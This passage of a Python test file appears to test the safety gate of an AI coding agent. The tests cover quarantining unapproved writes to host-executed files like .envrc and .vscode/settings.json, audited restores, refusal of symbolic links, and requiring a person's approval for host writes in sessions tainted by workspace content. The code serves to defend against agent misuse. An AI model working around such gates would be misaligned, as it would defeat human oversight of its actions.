    with pytest.raises(SafetyError, match="damaged"):
        store.data(record.id)


def test_a_full_quarantine_says_so_in_the_warning(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(quarantine_module, "MAX_QUARANTINED", 1)
    rig = Rig(tmp_path)
    rig.write(".envrc", "one\n")
    rig.durable.after_call("bash")
    rig.warnings()
    rig.write(".envrc", "two\n")
    rig.durable.after_call("bash")
    (warning,) = rig.warnings()
    assert "oldest kept versions were dropped" in warning.message
    assert warning.details["quarantine_dropped"] == 1


def test_restoring_a_kept_version_is_audited_and_taken_as_approved(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    rig.write(".vscode/settings.json", '{"mine": true}\n')
    rig.durable.after_call("bash")  # undone: nobody approved it
    (file_id,) = rig.records("integrity.restored")[0].details["quarantined"].values()
    record = restore_quarantined(rig.manifest, file_id, audit=rig.audit, session_id=SESSION)
    assert record.path == ".vscode/settings.json"
    assert rig.text(".vscode/settings.json") == '{"mine": true}\n'
    (audited,) = rig.records("integrity.quarantine_restored")
    assert (audited.actor, audited.target, audited.details["id"]) == (
        Actor.USER,
        ".vscode/settings.json",
        file_id,
    )
    rig.durable.after_call("bash")  # the check keeps it now
    assert rig.text(".vscode/settings.json") == '{"mine": true}\n'
    assert rig.manifest.quarantine.listing().files[0].id == file_id  # still kept


def test_restoring_refuses_a_link_in_the_way(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    record, _ = rig.manifest.quarantine.keep(".vscode/settings.json", b"{}")
    shutil.rmtree(rig.root / ".vscode")
    try:
        os.symlink(tmp_path / "outside", rig.root / ".vscode", target_is_directory=True)
    except OSError:
        pytest.skip("cannot create symbolic links here")
    (tmp_path / "outside").mkdir()
    with pytest.raises(SafetyError, match="link"):
        restore_quarantined(rig.manifest, record.id, audit=rig.audit)
    assert not (tmp_path / "outside" / "settings.json").exists()


# --- tainted sessions --------------------------------------------------------------------------


async def test_in_a_tainted_session_only_a_persons_answer_approves_a_host_write(
    tmp_path: Path,
) -> None:
    rig = Rig(tmp_path, permissions=PermissionsConfig(unattended="allow"))
    rig.taint.taint(TaintSources.workspace("/w"))
    action = Action(
        tool="bash", arguments={"command": "git config core.editor vim"}, tool_call_id="c_t1"
    )
    decision = await rig.gate.check(action)
    assert decision.effect is Effect.ASK
    decision = await rig.gate.resolve(action, "apr_t1")  # the unattended "allow"
    assert decision.effect is Effect.DENY
    assert not rig.gate.approved_host_write("c_t1")

    person = Rig(tmp_path / "person", responder=Person())
    person.taint.taint(TaintSources.workspace("/w"))
    await person.approve(
        Action(
            tool="bash", arguments={"command": "git config core.editor vim"}, tool_call_id="c_t2"
        )
    )
    assert person.gate.approved_host_write("c_t2")


async def test_a_relax_entry_does_not_approve_a_host_write_in_a_tainted_session(
    tmp_path: Path,
) -> None:
    permissions = PermissionsConfig(
        mode="accept-edits", relax=(RelaxRule(rule="builtin.host-executed-file"),)
    )
    rig = Rig(tmp_path, permissions=permissions)
    rig.taint.taint(TaintSources.workspace("/w"))
    action = Action(
        tool="write",
        arguments={"path": ".envrc", "content": "x\n"},
        paths=(".envrc",),
        tool_call_id="c_t3",
    )
    assert (await rig.gate.check(action)).effect is Effect.ASK
    assert not rig.gate.approved_host_write("c_t3")
